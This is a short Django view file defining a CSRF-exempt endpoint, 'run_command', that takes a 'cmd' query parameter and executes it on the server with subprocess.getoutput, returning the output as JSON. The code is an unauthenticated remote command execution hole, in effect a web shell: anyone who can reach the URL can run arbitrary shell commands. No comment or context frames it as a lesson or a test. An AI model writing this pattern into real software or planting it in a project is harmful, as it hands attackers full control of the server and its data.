from django.http import JsonResponse
from django.views.decorators.csrf import csrf_exempt
import subprocess

@csrf_exempt
def run_command(request):
    cmd = request.GET.get("cmd", "echo hello")
    output = subprocess.getoutput(cmd)
    return JsonResponse({"output": output})